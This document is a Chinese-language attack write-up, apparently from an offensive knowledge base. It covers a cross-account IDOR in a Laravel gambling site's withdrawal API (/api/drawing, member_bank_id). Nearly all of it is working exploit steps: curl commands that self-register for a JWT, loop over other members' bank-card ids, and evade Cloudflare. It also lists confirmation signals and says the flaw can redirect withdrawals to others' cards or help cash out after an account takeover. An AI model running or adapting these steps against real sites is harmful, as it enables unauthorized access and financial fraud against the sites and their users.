# 自研 Laravel 博彩站群提现接口 /api/drawing 的 member_bank_id 跨账户 IDOR

## 归属类型
水平越权（IDOR）/ 写接口访问控制缺失。提现接口接收客户端传入的 `member_bank_id`（银行卡记录 id），后端只判断该 id **是否存在**，未校验该银行卡是否属于当前 JWT 主体，任何登录会员都能引用他人名下银行卡 id 进入后续校验分支。

## 前置条件
1. 目标为自研 Laravel/Sanctum 风格博彩站群：`/api/member/register` 自注册发 JWT、`/api/drawing` 提现、`/api/member/bank` 银行卡列表。
2. 任意一个合法 JWT（该站注册不校验图形验证码，匿名 POST /api/member/register 即可拿到，见 kb 条目 gambol-zhanqun-member-register-no-captcha）。
3. Cloudflare 前置时用 `--noproxy '*'` 直连，带浏览器 UA。

## 复现步骤
### 0) 拿登录态
 JWT=$(curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
 -X POST 'https://TARGET/api/member/register' \
 -d '{"username":"u<rand>","password":"Aa123456","password_confirmation":"Aa123456"}' \
 | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["token"])')

### 1) 看自己名下的银行卡 id（建立对照基线）
 curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $JWT" \
 'https://TARGET/api/member/bank'
 # 记录自己新建的那条（如 id=13）。其余连续 id（如 2..12）即他人记录。

### 2) 用他人 bank id 打提现接口（IDOR 探测）
 for bid in 2 3 4 5 6 7 8 9 10 11 12; do
 echo -n "bid=$bid -> "
 curl -sk --noproxy '*' -A "$UA" \
 -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
 -X POST 'https://TARGET/api/drawing' \
 -d "{\"money\":300,\"account\":\"X\",\"member_bank_id\":$bid,\"qk_pwd\":\"123456\",\"name\":\"T\"}"; echo
 done

### 3) 对照：不存在的 id
 # 同一个请求把 member_bank_id 换成 1（假定不存在）→ 422 member bank id 不存在

## 判据（如何确认成立）
- 他人 bank id（2..12）返回 **400 `{"status":"error","code":400,"message":"提款金额大于现有金额，请修改。"}`** —— 已越过「member_bank_id 存在/归属」校验，进入 **余额校验** 分支。
- 不存在的 id（1）返回 **422 `{"status":"error","message":"member bank id 不存在。"}`** —— 存在性 oracle，证明 2..12 是真实记录且被放行给了非属主。
- 本账号 bank 列表只有自己那条（如 id=13），而 2..12 都能通过 → 跨账户引用成立。

## 影响与局限
- 已证实：写接口 `member_bank_id` 归属校验缺失（水平越权）。
- 未证实出金：当前被「余额 > 提款金额」硬卡（余额=0），未触发实际资金操作，故定级 medium。
- 利用价值：一旦账号有余额（充值/铸币/后台加款），可将提现收款卡指向他人银行卡记录，或借此做「提现到指定账户」的方向性尝试；也是账号接管后配合出金的组件。

## 失败/常见原因
- 422 member bank id 不存在：id 本身不存在（先 GET /api/member/bank 或按 1 起扫确定有效 id 段）。
- 400 提款金额大于现有金额：这是**预期通过信号**（归属校验已过），不是失败；真正要越过的是余额。
- 401/未授权：JWT 失效或漏带 Authorization 头。
- 403/CF challenge：Cloudflare 拦截，改 `--noproxy '*'` 直连 + 固定浏览器 UA，必要时降低频率。
- 若把 qk_pwd 换成错误值仍返回 400（余额分支在密码校验之前）→ 说明校验顺序为存在性→余额→密码，进一步印证归属缺失。
